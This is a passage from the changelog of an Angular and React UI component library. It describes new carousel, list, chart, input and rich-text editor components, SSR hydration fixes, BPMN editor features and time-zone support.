  `tools/package-check-allowlist.json` with a reason (empty today).
- **`license-boundary-check`**: no MIT package may depend on — or, in its
  built JavaScript, import — a commercial package (ADR 0003 list), and
  every `license` field and `LICENSE` file must match that list.
- **`size-check`**: gzip budgets per published entry point, generated from
  the dist folders, baseline in `tools/size-budgets.json`, fails on more
  than 10 % growth.
- **Release workflow** (`.github/workflows/release.yml`): manual or `v*`
  tag; builds, runs the gates, publishes in dependency order with npm
  trusted publishing and `--provenance`, inside the protected
  `npm-publish` environment, and attaches a CycloneDX SBOM to the GitHub
  release.
- **Commit lint** on pull requests (`commitlint.config.mjs`, conventional
  commits; accepts the repo's `merge:` and multi-type headers).

### Carousel, action sheet, list / data view and tile layout (W8d) — `@oge-ui/layout`, `@oge-ui/overlay`, `@oge-ui/react-layout`, `@oge-ui/react-overlay`, `@oge-ui/behavior`, `@oge-ui/locales`

Five new components in both render layers; their decisions (index and
layout arithmetic, keyboard maps, ARIA shapes, timers, state validation, the
modal machine) live in `@oge-ui/behavior` cores, so the two layers only draw
markup:

- **Carousel** (`@oge-ui/layout/carousel`, `<OgeCarousel>`): the WAI-ARIA APG
  carousel — a labelled region with `aria-roledescription="carousel"`, slides
  named "Beach, 2 of 5", off-screen slides `inert`. Data-driven `items` (image
  - frosted caption, `[ogeCarouselSlideTemplate]` / `renderSlide`) and
    declarative `oge-carousel-slide` / `<OgeCarouselSlide>` children; previous /
    next buttons (`aria-disabled` at the ends, so they keep focus); a dot or
    thumbnail picker that is an APG tab list with one slide per view and a row
    of `aria-current` buttons with several (`slidesPerView`, `gap`); `loop`
    (rewinds, never clones slides); autoplay that pauses on hover and while the
    tab is hidden, **stops** when keyboard focus enters, always renders its
    rotation control first (WCAG 2.2.2), turns the slides' `aria-live` off while
    rotating and starts stopped under `prefers-reduced-motion`. The track is a
    script-driven scroll-snap container; touch, pen and mouse swipes run on the
    shared `beginPointerGesture` (vertical pans still scroll the page, Escape
    cancels) and RTL mirrors the picker keys and offsets. `[(selectedIndex)]`,
    `slideChanged` (with its `source`), `autoplayChanged`, `next()` /
    `previous()` / `goTo()` / `play()` / `pause()` / `focus()`.
- **Action sheet** (`@oge-ui/overlay`, `<OgeActionSheet>` in
  `@oge-ui/react-overlay`): a bottom sheet of actions — icons, descriptions,
  destructive and disabled rows, a `bottom` group after a divider, a Cancel
  button — as a modal `role="dialog"` labelled by its title and portaled to
  `<body>`, on `OgeActionSheetCore`: the shared focus trap, ref-counted scroll
  lock, inert background, overlay Escape stack and focus restore, backdrop
  dismissal and a swipe down from the handle on `beginPointerGesture`. The
  actions are an APG menu (one tab stop, ↑/↓ wrap past disabled rows,
  Home / End). `[(opened)]`, cancelable `opening` / `closing` (with the close
  `reason`), `closed`, `itemClick` (`keepOpen`), an item template / render
  prop, and `open()` returning a promise of the chosen action. The bottom edge
  pads with `env(safe-area-inset-bottom)`; on wide screens the sheet floats.
  New optional overlay messages `actionSheetCancel` / `actionSheetLabel`.
- **List view** (`@oge-ui/layout/list-view`, `<OgeListView>`): a templated list
  that is an APG listbox when it selects (single / multiple, Shift ranges,
  Ctrl+A, `aria-activedescendant` — the focus model that survives windowing)
  and a roving-tab-stop list when it does not; sticky labelled group headers;
  fixed-height virtual scrolling for 10 000+ rows on core's `OffsetTree`; a
  search field with accent-insensitive matching and announced result counts;
  a load-more button or infinite scroll with announced arrivals; swipe / hover
  item actions with `aria-keyshortcuts` keyboard twins.
- **Data view** (`@oge-ui/layout/data-view`, `<OgeDataView>`): templated items
  in responsive columns resolved by a container query on the view's own width
  (or one per row), a grid / list layout switch, folded multi-word search,
  locale-aware sorting, a filter hook, a built-in pager on behavior's
  pagination decisions with focus management and announcements, remote
  operations through `optionsChanged`, loading skeletons, and optional
  single / multiple selection as an APG listbox with 2-D keyboard navigation.
- **Tile layout** (`@oge-ui/layout/tile-layout`, `<OgeTileLayout>`): a
  dashboard of tiles on a CSS grid with column and row spans, drag-by-header
  reordering and corner-handle resizing on the shared pointer gesture (Escape
  cancels), and keyboard twins — Ctrl+Arrow moves, Ctrl+Shift+Arrow resizes,
  mirrored in RTL and announced through the shared live region. Cancelable
  `reordering` / `resizing` → `reordered` / `resized` → `layoutChanged` fire
  identically for pointer, keyboard and API; a serializable `[(state)]` with
  `getState()` / `applyState()` passes through the `sanitizeOgeTileLayoutState`
  validator. Declarative `oge-tile-layout-item` children or the `items` twin,
  header / content slots or render props; one column below 480px of its own
  width.
- **Locales**: new `layout.carousel`, `layout.listView`, `layout.dataView` and
  `layout.tileLayout` slices plus the two overlay keys, translated in all ten
  packs and wired into `provideOgeLocale()` / `<OgeLocaleProvider>`.
- **Packaging**: `@oge-ui/react-layout` now declares its `@oge-ui/core`
  dependency (the list and data views format plural messages and run the
  type-ahead buffer from it) and keeps it external in the build.
- **Docs**: overview and API pages for both frameworks (`/components/carousel`,
  `/list-view`, `/data-view`, `/tile-layout`, `/overlay/action-sheet`), gallery
  cards, landing tiles, Playwright + axe specs and regenerated `llms.txt`
  files. The React demos load only their component's stylesheet, keeping every
  demo inside the `anyComponentStyle` budget.

### SSR and hydration proof (W5a) — `@oge-ui/behavior`, `@oge-ui/bpmn-engine`, `@oge-ui/bpmn`, `@oge-ui/gantt`, `@oge-ui/react-overlay`, `@oge-ui/react-gantt`, `@oge-ui/react-scheduler`, `@oge-ui/react-inputs`

Every SSR / hydration claim in the docs is now backed by a test, and the
tests surfaced six library fixes:

- **React popup ids are SSR-safe.** `useAnchoredPanel` derives `panelId`
  from `useId()` instead of the panel machine's module counter
  (`OgeAnchoredPanelCoreOptions.id`, new). The drop-down button's and the
  scheduler date navigator's `aria-controls` are server-rendered, so the
  counter made every SSR page with one hydrate with a mismatched attribute
  (and pointed `aria-controls` at nothing).
- **Clock-dependent decoration waits for hydration (React).** The Gantt today
  marker and the scheduler's now-line are positioned from the wall clock; a
  page hydrated minutes after it was rendered put them at a different pixel
  and React reported a mismatch. They now render from the first post-hydration
  frame (`useSyncExternalStore`); a client-only mount still paints them in its
  first frame.
- **`<select>` options carry their selection in server HTML.** The Gantt
  toolbar / dependency editor and the BPMN properties panel bind
  `[attr.selected]` beside `[selected]`: the server DOM has no `selected`
  property, so the prerendered markup showed the first option until
  hydration.
- **Direction observers use the element's own window.** `observeDirection`
  (`@oge-ui/behavior`) and its BPMN twin look up `MutationObserver` on the
  element's `defaultView`: a server DOM has none (nothing observed), and a
  process that holds a server DOM beside jsdom no longer hands one realm's
  node to the other's observer — the BPMN editor's constructor threw there.
- **Unsafe item images render no `src` (React inputs).** The select box,
  autocomplete and tag box passed an image URL `sanitizeResourceUrl` rejects
  (an SVG `data:` URL, say) through as `about:blank`, which an `<img>` then
  loads — a violation under any strict `img-src`. They now omit `src`, as
  the signature pad already did.
- **Docs site hydrates** (`provideClientHydration(withEventReplay())`) — all
  146 prerendered routes, Angular and `?framework=react`, with a silent
  console under the production CSP.

Known issue (Angular 22.2, upstream): with `withEventReplay()`, Angular
inserts the replay bootstrap `<script>` into `<body>` after computing the
hydration annotations, so nodes it locates by a path from `<body>` — content
projected into `<oge-tab>` / `<oge-step>` and rendered by `<oge-tab-panel>` /
`<oge-stepper>` — are one sibling off and the client fails with NG0509. The
docs fold the call into the contract script from a `BEFORE_APP_SERIALIZED`
hook (`apps/dev-app/src/app/event-replay-script.ts`); an SSR app using those
components with event replay needs the same hook, or the template form
(`ogeTabContentTemplate`). `apps/ssr-smoke` pins the bug so the workaround is
dropped once Angular fixes the ordering.

The proof (ARCHITECTURE → "SSR and hydration"): `apps/ssr-smoke` — a
`renderApplication` smoke render per Angular family in plain Node, an Angular
hydration round trip per family, and a React `renderToString` (Node) →
`hydrateRoot` (StrictMode) spec per React family; `apps/dev-app-e2e/ssr` —
the hydration crawl over every prerendered route and a strict-CSP + Trusted
Types run (`npx nx run dev-app-e2e:e2e-ssr`, new `e2e-ssr` CI job);
`tools/check-use-client.mjs` (`npx nx run @oge/source:use-client-check`,
CI verify) — every React dist file leads with `'use client'`.

### Layout and feedback components (W8a) — `@oge-ui/layout`, `@oge-ui/buttons`, `@oge-ui/react-layout`, `@oge-ui/react-buttons`, `@oge-ui/behavior`, `@oge-ui/locales`

Seven new components in both render layers, each a secondary entry with its
decisions in a shared `@oge-ui/behavior` core:

- **Avatar and avatar group** (`@oge-ui/layout/avatar`): image → initials →
  icon fallback chain (`ogeResolveAvatarContent`, locale-aware initials),
  five sizes, circle / rounded / square, a presence dot spoken through the
  accessible name (`withStatus`), `decorative` for avatars next to a visible
  name, `imageLoaded` / `imageFailed`. The group stacks items or projected
  avatars, folds the rest into a "+N" surplus avatar (`max` counts it, `total`
  covers partially loaded lists) and passes size and shape down.
- **Badge** (`@oge-ui/layout/badge`): count (with a `max` — "99+"), dot or
  short text, stand-alone or overlaid on any content at four logical corners
  (`overlap: 'circle'` for round hosts), severities, `showZero` / `invisible`.
  The glyph is `aria-hidden`; a plural-aware description ("5 new items") is
  wired into the anchored control's `aria-describedby`, and `announce` speaks
  changes in a polite live region.
- **Chip and chip list** (`@oge-ui/layout/chip`): stand-alone chips that toggle
  (`aria-pressed`) or remove (a real ✕ button, Delete / Backspace), icons and
  leading avatars; a data-driven list that renders the APG listbox when it
  selects (single / multiple, roving focus, `aria-keyshortcuts` for removal),
  a layout grid when it only removes, a plain list otherwise. Cancelable
  `itemRemoving`, `itemRemoved`, `selectionChanged`, `itemClick`, focus that
  follows a removal, and a chip template / render prop.
- **Alert** (`@oge-ui/layout/alert`): inline info / success / warning / error
  message with a title, an actions slot, a custom icon slot and a dismiss
  button; `role="alert"` for errors and warnings, `role="status"` otherwise
  (`live` overrides, `off` for permanent notes); soft / outlined / filled;
  cancelable `closing`, `closed`, `[(visible)]`, `show()` / `close()`; focus
  moves on when the dismissed alert held it.
- **Timeline** (`@oge-ui/layout/timeline`): an ordered list, vertical or
  horizontal, items on the start or end side or alternating, an opposite
  column, severity markers with icons and an outlined variant, `Date` times
  formatted in the locale inside `<time datetime>`, and content / marker /
  opposite templates (render props in React).
- **App bar** (`@oge-ui/layout/app-bar`): top or bottom bar with start / center
  / end sections, static / sticky / fixed placement padded with
  `env(safe-area-inset-*)`, default / primary / inverse / transparent colours,
  three sizes, an elevation, and an opt-in landmark (`banner`,
  `contentinfo`, `navigation`, `region`).
- **Floating action button and speed dial** (`@oge-ui/buttons/fab`, the
  buttons package's first secondary entry): six pinned positions with
  safe-area insets, fixed / absolute / static modes, three sizes, an extended
  label; the speed dial follows the APG menu-button pattern (arrow keys along
  the dial axis, RTL-aware, wrap, Escape returns focus, Tab closes), unfolds
  away from its edge or in an explicit direction, opens on click or hover and
  shows its action labels on hover, always or never.
- **Tokens**: `--oge-avatar-bg` / `--oge-avatar-fg` (derived, every theme),
  `--oge-z-fab` (800) and `--oge-z-app-bar` (700).
- **Locales**: new `layout.avatar`, `layout.badge`, `layout.chip`,
  `layout.alert` and `fab` slices translated in all ten packs and wired into
  `provideOgeLocale()` / `<OgeLocaleProvider>` (the avatar, badge and timeline
  configs also take the pack's `locale`).
- **Docs**: overview and API pages for both frameworks (`/components/avatar`,
  `/chip`, `/alert`, `/timeline`, `/app-bar`, `/buttons/fab`), gallery cards,
  landing tiles and regenerated `llms.txt` files.

### Input components (W8b) — `@oge-ui/inputs`, `@oge-ui/react-inputs`, `@oge-ui/behavior`, `@oge-ui/locales`

Six new editors, each a secondary entry point of `@oge-ui/inputs`
(`rating`, `otp-input`, `signature-pad`, `list-box`, `transfer-list`,
`mention`) with a React twin in `@oge-ui/react-inputs`. The logic is shared
through new `@oge-ui/behavior` cores, so both layers run the same code.
Every editor works with `[(value)]`, Signal Forms `[formField]` and reactive /
template forms (CVA) in Angular, and with a controlled / uncontrolled pair in
React. All strings are in `OgeInputsMessages`, translated in all ten locale
packs.

- **Rating** (`oge-rating` / `<OgeRating>`): `0`…`max` in steps of
  `precision` (half stars, tenths for averages), `null` = not rated; an APG
  slider by default (arrows follow the reading direction, PageUp/PageDown,
  Home/End, digits, Delete clears) or `semantics="radiogroup"` with a roving
  tab stop; clear on re-click (`allowClear`), hover preview (`hoverChanged` /
  `onHoverChange`), `icon` star / heart / circle, `selection` continuous /
  single, item templates rendered in an empty and a clipped filled layer so
  fractional fills work with any markup. Core: `rating-core.ts`.
- **OTP input** (`oge-otp-input` / `<OgeOtpInput>`): `length` cells in one
  labelled group with a single Tab stop, `numeric` / `alphanumeric` /
  `alphabetic` (script and full-width digits fold to ASCII), `letterCase`,
  `masked`, `groupSize` separators, paste and SMS autofill
  (`autocomplete="one-time-code"`) distributed over the cells, Backspace /
  Delete / arrow rules, `completed` / `onCompleted`. The value is always a
  contiguous prefix. Core: `otp-core.ts`.
- **Signature pad** (`oge-signature-pad` / `<OgeSignaturePad>`): pointer
  drawing on `beginPointerGesture` (a tap is a dot, Escape cancels a stroke),
  speed-based smooth strokes stored surface-normalized so resizes redraw
  exactly, undo / clear, PNG or SVG data URL value (`toDataUrl()`, `toSvg()`;
  PNG falls back to SVG without a canvas), a keyboard-accessible typed
  signature mode, read-only. Stored SVG values round-trip as editable
  strokes; external images go through `sanitizeResourceUrl` in both layers.
  Core: `signature-core.ts`.
- **List box** (`oge-list-box` / `<OgeListBox>`): an APG listbox
  (`aria-activedescendant`) with single / multiple selection, Shift ranges,
  Ctrl+A, check boxes, groups, search, type-ahead, item / group templates and
  `selectionChanged` with added / removed items. `OgeListBoxCore` extends the
  select box's `OgeSelectListCore`, so expressions, search and grouping are
  the same code.
- **Transfer list** (`oge-transfer-list` / `<OgeTransferList>`): two list boxes
  with move selected / all buttons, Ctrl/⌘+arrow shortcuts and pointer drag
  between the lists — one cancelable `moving` → `moved` path for all three,
  announced through the shared live announcer; per-list search and counts,
  stacks below 520px of its own width. Core: `transfer-list-core.ts`.
- **Mention** (`oge-mention` / `<OgeMention>`): a text area (or single-line
  combobox) with one or more triggers (`@`, `#`, …), static, function or
  async suggestion sources, a caret-anchored popup on `OgeAnchoredPanel` /
  `useAnchoredPanel` (`ogeCaretRect`), item templates, plain-text tokens and a
  `mentions` model that tracks edits by text diff. Core: `mention-core.ts`.
- **Tokens**: `--oge-rating-color`, `--oge-rating-empty-color`,
  `--oge-signature-ink`, `--oge-signature-bg` (derived, in every theme).

### Chart components (W8c) — `@oge-ui/charts`, `@oge-ui/react-charts`, `@oge-ui/charts-engine`, `@oge-ui/locales`

- **Gauges**: `oge-circular-gauge` / `<OgeCircularGauge>` (arc from
  `startAngle` to `endAngle` in degrees, needle / bar / marker `indicator`,
  `barBase`, `subvalues`, value text) and `oge-linear-gauge` /
  `<OgeLinearGauge>` (horizontal or vertical, bar or marker, mirrored in RTL).
  Both share `scale` (1-2-5 major and minor ticks, `labelFormat`), coloured
  `ranges` whose `label` is spoken with the value, and `role="meter"`
  semantics (`aria-valuenow` clamped, `aria-valuetext` with the range). The
  indicator sweeps in from the minimum and transitions on change through CSS
  (`transform` / `stroke-dasharray` over a fixed `pathLength`) — off under
  `prefers-reduced-motion`.
- **Bullet chart**: `oge-bullet-chart` / `<OgeBulletChart>` — qualitative bands
  (default shades darkest = poor), value bar and target marker, horizontal or
  vertical, RTL, a hover tooltip and an accessible name speaking value and
  target.
- **Sparkline**: `oge-sparkline` / `<OgeSparkline>` — `line`, `area`, `bar`,
  `winloss`, first / last / min / max `markers`, an optional tooltip and a
  summary label. Its own entry points, `@oge-ui/charts/sparkline` and
  `@oge-ui/react-charts/sparkline`, never load the cartesian chart (the
  Angular config moved to `@oge-ui/charts/config` for that; the primary entry
  re-exports everything unchanged).
- **Funnel / pyramid**: `oge-funnel-chart` / `<OgeFunnelChart>` —
  `dynamicSlope` or `dynamicHeight`, neck, inverted, inside or outside
  labels with connectors, conversion rates (share of first / previous stage)
  in the tooltip, announcements and sr table, legend, selection, keyboard.
- **Heatmap**: `oge-heatmap` / `<OgeHeatmap>` — category × category cells
  through `OgeChartColorScale` (linear stops blended with `color-mix()`, theme
  tokens included, or segmented bands), a colour-scale legend, APG-grid
  keyboard navigation and a two-dimensional sr table.
- **Treemap and sunburst**: `oge-treemap` / `<OgeTreemap>` (squarified or
  slice-and-dice, group headers, fitted labels, palette or value colours) and
  `oge-sunburst-chart` / `<OgeSunburstChart>` (one ring per level) on one
  hierarchy model — nested or flat (`idField` + `parentField`) data,
  drill-down with a breadcrumb, `[(rootKey)]` / `rootKey`, `drillTo()` /
  `drillUp()`, treeview-like keys.
- **Sankey**: `oge-sankey-chart` / `<OgeSankeyChart>` — longest-path columns,
  throughput heights, relaxed positions, cycles tolerated, links coloured by
  source / target / neutral, hover highlighting, column keyboard navigation,
  RTL.
- **Vector map**: `oge-vector-map` / `<OgeVectorMap>` — GeoJSON polygons,
  Mercator or equirectangular projection, choropleth by key, labels, wheel /
  pinch / button / keyboard zoom and drag pan on the shared gesture machine,
  spatial arrow-key region navigation.
- **Engine**: the models, layouts (`squarify`, `layoutSankey`, `layoutFunnel`,
  gauge geometry), colour scales, hierarchy, keyboard maps and the new
  `visuals` message block (`OgeChartsVisualMessages`, ICU plurals) are all
  framework-free in `@oge-ui/charts-engine`. The image / PDF exporters now
  resolve token colours set inline (`var()` / `color-mix()`) to their computed
  values.
- **Tokens**: `--oge-chart-heat-low` / `--oge-chart-heat-high` (literal, with
  dark and high-contrast values) and the derived `--oge-chart-track`,
  `--oge-chart-needle`, `--oge-chart-empty`, `--oge-chart-link`.
- **Locales**: the `charts.visuals` block in all ten packs.
- **Docs**: two new pages, `/components/charts/gauges` and
  `/components/charts/specialized`, in both layers, plus ten API blocks per
  layer.

### Rich-text editor (W8e) — `@oge-ui/editor`, `@oge-ui/react-editor` (new, MIT), `@oge-ui/behavior`, `@oge-ui/locales`, `oge-ui`, `@oge-ui/react`

Two new packages: `<oge-editor>` and `<OgeEditor>`, both thin render layers
over one editor machine in `@oge-ui/behavior` (`OgeEditorCore`).

- **Licence tier: MIT.** ADR 0003 and the open-core rule reserve the
  commercial tier for the heavy analytical products (pivot, scheduler, Gantt,
  Kanban, BPMN, charts); a rich-text editor is a form editor that every
  reference suite's free tier competes on (PrimeNG ships one), so it joins the
  MIT families — its engine lives in MIT `behavior`, it is part of the `oge-ui`
  and `@oge-ui/react` umbrellas, and `provideOgeLocale()` /
  `<OgeLocaleProvider>` cover it.
- **No `document.execCommand`.** The document is an immutable model (a flat
  list of blocks holding inline runs with marks); every keystroke, toolbar
  click and paste is a pure command on it, and the `contenteditable` DOM is
  re-rendered from the model (unchanged blocks keep their elements, so
  spell-check and IME sessions survive). IME compositions, the one edit a
  browser cannot be stopped from making, are read back from the DOM when they
  end; any `input` no handler intercepted triggers a full read-back.
- **Formatting:** bold, italic, underline, strikethrough, inline code,
  sub/superscript, text and highlight colours (the inputs colour palette),
  paragraph / headings / quote / code block, bulleted and numbered lists with
  nesting (Tab / Shift+Tab), links, images by URL, horizontal rules,
  alignment (logical start / center / end / justify), per-block `dir`, clear
  formatting — and the editor's own undo/redo history, typing coalesced into
  words.
- **Keyboard:** Ctrl/⌘ + B / I / U / K / Z / Y (and Shift+Z), Shift+X strike,
  E inline code, Alt+0…6 block formats, Shift+7 / 8 / 9 lists and quote,
  Shift+L / E / R / J alignment, `\` clear formatting, Shift+Enter line break;
  digits are read by physical key so the shortcuts work on every layout.
  Markdown shortcuts (`# `…`###### `, `- `, `1. `, `> `, ` ``` `,
  `---` + Enter); one undo restores the typed marker.
- **Toolbar:** the layout package's APG toolbar (roving focus, overflow menu
  that keeps toggle check marks), tooltips and `aria-keyshortcuts` with the
  platform's shortcut spelling, `aria-pressed` toggles, a block-format radio
  menu, colour popups and link / image dialogs on the overlay's `prompt()`.
  Configurable entries: built-in tool names, separators and
  `OgeEditorCustomTool` objects.
- **Sanitized HTML in and out.** One allowlist parser reads the bound value,
  pastes and `insertHtml()`: allow-listed tags and styles become model data,
  everything else is unwrapped or dropped with its content; links go through
  `sanitizeUrl`, images through `sanitizeResourceUrl` (`blob:` / `file:` and
  SVG never, `data:image/*` only with `allowDataImages`), colours are
  validated, `target` is only `_blank` and always gets `rel="noopener
noreferrer"`. The value is re-serialized from the model, which defeats
  mutation XSS. Word (list paragraphs, `mso-list:Ignore` markers, Office
  namespace tags, local images) and Google Docs (the `font-weight:normal`
  wrapper, styled spans) pastes are cleaned up; default black / white colours
  are dropped from pastes so dark themes keep working.
  `ogeSanitizeEditorHtml()` exposes the same allowlist.
- **Trusted Types and CSP:** the one `DOMParser` call runs behind the new
  `oge-ui#editor` policy; the live DOM is built with `createElement` and
  styles go through the CSSOM — no `innerHTML`, no
  `dangerouslySetInnerHTML`.
- **Forms:** standalone `[(value)]`, reactive forms (ControlValueAccessor,
  with `ogeEditorMaxLength()` counting text rather than markup) and Signal
  Forms (`FormValueControl`); React is controlled or uncontrolled with a ref
  handle (`exec`, `insertHtml`, `insertLink`, `undo`, `reset`, …).
  `maxLength` stops typing and pasting at the limit, `counter` shows
  characters and / or words (ICU plurals).
- **Accessibility:** `role="textbox"` + `aria-multiline`, label / hint /
  error / counter wired through `aria-labelledby` / `aria-describedby`,
  formatting toggles announced politely, forced-colours and reduced-motion
  blocks, RTL-mirrored directional icons, 16px text on coarse pointers,
  read-only (focusable) and disabled modes, placeholder, min / max height
  and a vertical resize handle.
- New tokens: `--oge-editor-bg`, `--oge-editor-toolbar-bg`,
  `--oge-editor-link`, `--oge-editor-code-bg`, `--oge-editor-quote-border`
  (derived, in every theme).
- `OgeEditorMessages` is translated in all ten locale packs (`editor` slice).

### BPMN editor depth (G5b) — `@oge-ui/bpmn`, `@oge-ui/react-bpmn`, `@oge-ui/bpmn-engine`, `@oge-ui/locales`

- **Validation**: a bpmnlint-style rule engine in the engine (`OgeBpmnLintRule
{ id, severity, check(model, context) }`, `OGE_BPMN_DEFAULT_LINT_RULES`:
  start / end events, disconnected and unreachable nodes, superfluous gateways,
  exclusive-gateway conditions and default flows, implicit splits and joins,
  labels, duplicate ids, sub-process start events, message flows between pools,
  attached boundary events), `lintBpmnDiagram()` for headless checks. Editor:
  `lint` (live badges whose text joins the element's accessible name, a header
  problems toggle and a problems panel — click / Enter selects and centers),
  `lintRules` (add / replace / re-grade / `'off'`), `validate()` and
  `lintChanged` / `onLintChanged`.
- **Extensibility**: `propertiesProviders` (groups of `text` / `textarea` /
  `select` / `checkbox` / `expression` / `list` / `custom` entries whose
  `set(value)` returns an undoable command; custom entries through
  `ng-template[ogeBpmnPropertiesEntry]` / `renderPropertiesEntry`),
  `paletteProvider` and `contextPadProvider` (icon, label, hotkey, action over
  an `OgeBpmnEditorApi`), `renderers` per node type built with the safe
  `bpmnSvg` builders (sanitized, no markup path; applied to the SVG / PNG
  export too) and Camunda-style element templates
  (`bpmnElementTemplatesProvider`, `applyElementTemplateCommand`).
- **Camunda / Zeebe**: `<bpmn:extensionElements>` is read into an editable
  `BpmnXmlElement` tree and written back deterministically; the opt-in
  `OGE_BPMN_CAMUNDA_PROVIDERS` preset edits `zeebe:taskDefinition`,
  `zeebe:ioMapping`, `zeebe:taskHeaders`, `camunda:assignee` /
  `candidateGroups` / `formKey` and `camunda:inputOutput`, declaring
  `xmlns:zeebe` / `xmlns:camunda` when needed; typed helpers
  (`bpmnZeebeTaskDefinition`, `setZeebeIoMappingCommand`, …) for scripts.
- **Event definitions keep their payloads**: timer date / duration / cycle,
  message / signal / error / escalation references with the definitions-level
  root elements (`BpmnDiagram.rootElements`, "New message" in the panel),
  conditional conditions and link names — imported, editable and exported.
- **Modeling**: a documentation field on every element and the process;
  drag re-parenting into and out of pools, lanes and expanded sub-processes
  (target highlight, one undo step) with the keyboard "Move to…" select as its
  twin (`moveToContainerCommand`); `exportPng()` rasterizes the SVG export.
- **New message keys** (optional blocks `lint`, `extensions`, `camunda`,
  filled from English by `fillBpmnMessages`, translated in all ten locale packs).
- **Behaviour changes**: `<bpmn:documentation>` and attribute-less
  `<bpmn:extensionElements>` are no longer kept in `foreignChildren` — they are
  the `documentation` / `extensionElements` fields; definitions-level
  messages, signals, errors and escalations moved from
  `foreignDefinitionsChildren` to `rootElements`; an imported event-definition
  id is kept instead of being rewritten to `{eventId}_def`; process-level
  documentation and extension elements of the default process are imported
  instead of being dropped with a warning; a node placed inside an expanded
  sub-process becomes its child.

### Time zones and remote range loading (W7) — `@oge-ui/core`, `@oge-ui/scheduler`, `@oge-ui/react-scheduler`, `@oge-ui/scheduler-engine`, `@oge-ui/gantt`, `@oge-ui/react-gantt`, `@oge-ui/gantt-engine`

- **Zoned date math in core**: `ogeTzOffset`, `ogeZonedParts`, `ogeFromZoned`
  (`compatible` / `earlier` / `later` for skipped and repeated wall times),
  `ogeToWallClock` / `ogeFromWallClock` / `ogeConvertWallClock`,
  `ogeZonedStartOfDay`, `ogeZonedDayMinutes`, `ogeTimeZones`, `ogeTimeZoneLabel` —
  `Intl.DateTimeFormat` offsets only, no time-zone database.
- **Scheduler time zones**: `timeZone` (IANA) for display — slots, day boundaries
  (23- and 25-hour DST days), the now-line, drag / resize snapping and recurrence
  follow the zone's clocks while stored dates stay instants;
  `startTimeZoneExpr` / `endTimeZoneExpr` per appointment (a series recurs on its
  own zone's clocks); `showTimeZoneEditor` adds start / end zone pickers to the
  editor; RRULE blocks honour `DTSTART;TZID=` / `RDATE;TZID=` / `EXDATE;TZID=`;
  the iCalendar export writes `TZID=` values and the import reads them.
- **Scheduler remote data**: `dataSource` accepts an `OgeSchedulerDataSource`
  whose `load({ startDate, endDate, resources, signal })` runs per visible range,
  with the neighbouring periods prefetched, navigation debounced, stale ranges
  aborted, a range cache, a loading status line (`aria-busy`) and `reload()`;
  CRUD goes through its `insert` / `update` / `remove`. `remoteFiltering` gives a
  filtering core `DataSource` the same per-range loading.
- **Gantt time zones**: `timeZone` for the bars, the scale, today, the progress
  line, strip lines and the work calendar's working days.
- **New message keys** (optional, filled from English, translated in all ten locale
  packs): editor `startTimeZoneLabel`, `endTimeZoneLabel`, `timeZonePlaceholder`;
  grid `loadingLabel`, `loadErrorLabel`.
- **Behaviour changes**: an RRULE block with `TZID=` used to be rejected — it is now
  expanded in that zone (an unknown zone name is still rejected); iCalendar `TZID`
  values used to be read as local wall time and are now converted from their zone,
  and imported events keep the zone in `startTimeZone` / `endTimeZone`;
  `rangeSelected`, `cellClick` and `getStartViewDate()` carry instants (identical to
  1.x without a `timeZone`).

### Overlay, navigation, layout and buttons depth (G5a) — `@oge-ui/overlay`, `@oge-ui/navigation`, `@oge-ui/layout`, `@oge-ui/buttons`, `@oge-ui/behavior` and their React twins

- **Popover**: `oge-popover` + `[ogePopover]` / `<OgePopover>`. It has a title, footer
  actions, a close button and a callout arrow. Triggers are click, hover (with a grace period
  into the panel), focus and manual. A `modal` popover traps focus; a non-modal one follows
  the APG disclosure, and Tab leaves it as if it were inline. Cancelable `opening` /
  `closing` carry reasons; open state is two-way `[(visible)]` (React: `open` /
  `defaultOpen` / `onOpenChange`); `open()` / `close()` / `toggle()`.
- **Tooltip**: template or render-prop content (`ogeTooltip` accepts a `TemplateRef` plus
  `tooltipContext`; React `content`), a callout arrow (`tooltipArrow` / `arrow`), `showMode`
  `'hover' | 'focus' | 'click' | 'manual'`, `maxWidth`, and imperative `open()` /
  `close()` / `toggle()` (`exportAs: 'ogeTooltip'`, React ref handle).
- **Context menu**: CSS-selector target delegation (`contextMenuTarget` / `target`), a
  cancelable `opening` event that carries the target element and may rebuild `items` per
  target, and imperative `open(x, y)` / `open(event)` (`exportAs: 'ogeContextMenu'`, React
  handle).
- Behavior: `OgePopoverCore`, `resolvePopupArrow` (also the anchored panel's `arrow`
  option), tooltip show modes, the context-menu open pipeline, and the
  `popoverShowDelayMs` / `popoverHideDelayMs` timings.
- **Dialog helpers**: `confirm()` / `alert()` / `prompt()` on `OgeModalService` and on
  React `useOgeModals()`. They return promises (`boolean` / `void` / `string | null`) and
  render as APG alert dialogs with severity icons, localized OK / Cancel, a `danger`
  style whose initial focus is on Cancel, Enter = OK and Escape = Cancel, and sync or
  async prompt validation (`aria-invalid` / `aria-describedby`). The modal also gains
  `dialogRole` and `ariaDescribedBy`.
- **Non-modal window**: `oge-window` / `<OgeWindow>`. Several windows can be open at
  once. A shared z-order brings the pressed or focused window to the front. It drags by
  the title bar and resizes from 8 handles, with a keyboard twin (arrows move,
  Ctrl+arrows resize, Shift for 1px steps). It has minimize / maximize / restore with
  a cancelable `stateChanging`, `keepInViewport`, `position`, nine placements, and the
  `moved` / `resized` / `activated` events.
- **Modal placements**: `placement` gains `bottom`, `start`, `end` and the four corners
  (`top-start` … `bottom-end`), all logical and RTL-aware.
- **Load panel**: `oge-load-panel` / `<OgeLoadPanel>` (`@oge-ui/layout/load-panel`).
  It is a shading overlay over its parent, a `target` or the full screen, with a
  message and indicator, `showDelay` and `minDisplayTime`. The target gets a
  ref-counted `aria-busy`, and the message is announced through the shared live
  announcer. `@oge-ui/react-layout` now peers on `react-dom`.
- **Circular progress**: `type="circular"` on `oge-progress-bar` / `<OgeProgressBar>`.
  It is an SVG ring with `size` and `thickness`, a centred label and an indeterminate
  spin.
- **Panel bar**: `oge-panel-bar` / `<OgePanelBar>` (`@oge-ui/layout/panel-bar`). It
  takes nested groups and content items, `expandMode` `'single' | 'multiple' | 'full'`,
  and `[(selectedKey)]` / `[(expandedKeys)]`. It follows the APG disclosure pattern,
  with arrow-key navigation as an extra.
- **Expansion panel**: `oge-expansion-panel` / `<OgeExpansionPanel>`
  (`@oge-ui/layout/expansion-panel`). A single APG disclosure with `[(expanded)]`,
  cancelable `expanding` / `collapsing`, `expandGuard`, header actions and lazy
  content.
- **Toggle button**: `oge-button` / `<OgeButton>` gain `toggle` with a two-way
  `selected` (React: `selected` / `defaultSelected` / `onSelectedChange`). It renders
  `aria-pressed`, fires `selectedChanged { selected, previousValue, event }`, and
